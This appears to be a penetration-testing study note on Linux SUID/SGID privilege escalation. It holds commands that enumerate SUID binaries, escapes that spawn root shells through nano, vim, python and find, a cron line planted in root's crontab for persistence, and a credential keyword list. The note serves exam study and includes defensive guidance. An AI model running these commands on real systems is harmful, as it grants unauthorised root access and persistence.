```markdown
---
tags:
  - cpts
  - penetration-testing
  - special-permissions-suid-sgid
date: "2023-10-15"
status: complete
difficulty: intermediate
---

# Special Permissions (SUID/SGID)

> **🎯 Objective:** Understand and exploit SUID and SGID permissions to escalate privileges.

---

## 📋 Overview

Special permissions such as SUID (Set User ID) and SGID (Set Group ID) allow programs to execute with elevated privileges, providing potential privilege escalation vectors through vulnerable or misconfigured binaries.

**Key Concepts:**
- **SUID**: Execute program with owner's privileges.
- **SGID**: Execute program with group's privileges.
- **GTFOBins**: Exploitation techniques for SUID/SGID binaries.

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
find / -user root -perm -4000 -exec ls -ldb {} \; 2>/dev/null
find / -type f -perm -u=s 2>/dev/null
```

### Service-Specific Enumeration
```bash
# SUID binaries (most common)
find / -user root -perm -4000 -exec ls -ldb {} \;
find / -perm -u=s -type f

# SGID binaries
find / -user root -perm -2000 -exec ls -ldb {} \; 2>/dev/null
find / -perm -g=s -type f
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `nano`, `vim` | Text editors with SUID can be exploited for privilege escalation. |
| `python`, `python3` | Interpreters with SUID allow running arbitrary code as root. |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| SUID/SGID binaries with root privileges | High risk of privilege escalation | Critical |
| Text editors (nano, vim) with SUID bit | Can be exploited to gain shell access | High |

### Misconfiguration Checklist
- [ ] Remove unnecessary SUID bits on critical binaries.
- [ ] Audit SUID binaries regularly for security vulnerabilities.
- [ ] Monitor for new SUID/SGID binaries.

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Text Editors (nano, vim)
```bash
# If nano has SUID bit
nano
Ctrl+R Ctrl+X
reset; bash 1>&0 2>&0

# If vim has SUID bit  
vim -c ':!/bin/bash'
```

### Attack Vector 2: Interpreters (python, python3)
```bash
# If python has SUID bit
python -c "import os; os.setuid(0); os.system('/bin/bash')"
python3 -c "import os; os.setuid(0); os.system('/bin/bash')"
```

### Attack Vector 3: File Utilities (find)
```bash
# If find has SUID bit
find . -exec /bin/bash \; -quit
find . -exec /bin/sh \; -quit
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Check for common exploitable SUID binaries
find / -type f -perm -4000 2>/dev/null | grep -E "(nano|vim|vi|find|python|less|more|tail|head|awk|sed)"

# GTFOBins one-liner check
for i in $(find / -type f -perm -4000 2>/dev/null | xargs basename | sort -u); do echo "Check GTFOBins for: $i"; done
```

### Persistence & Lateral Movement
```bash
# Create a cron job to maintain persistence
echo "* * * * * /bin/bash -c 'whoami > /tmp/whoami.txt'" >> /var/spool/cron/root
```

---

## 🗺️ Exam Mental Model

```text
SUID -> Execute as owner's privileges
SGID -> Execute as group's privileges
GTFOBins -> Exploitation techniques for SUID/SGID binaries
```

> [!SUCCESS] Special Permissions Rule of Thumb
> Always check for SUID and SGID permissions on critical binaries.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Text editors with SUID bit | Regularly audit SUID/SGID binaries | Remove unnecessary SUID bits |
| Interpreters (python) with SUID bit | Monitor for new SUID/SGID binaries | Harden file permissions |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. SUID and SGID allow programs to execute with elevated privileges.
> 2. Common exploitable binaries include text editors, interpreters, and file utilities.
> 3. GTFOBins provides techniques for exploiting SUID/SGID permissions.

---

## 🔗 Related Topics

- [[Privilege Escalation]]
- [[Binary Exploitation]]
- [[File Permissions]]

---

## 🧪 Practice

- [ ] HTB Room: Special Permissions
- [ ] CTF Challenge: PrivEsc via SUID
- [ ] Reproduce exploit manually without tools
```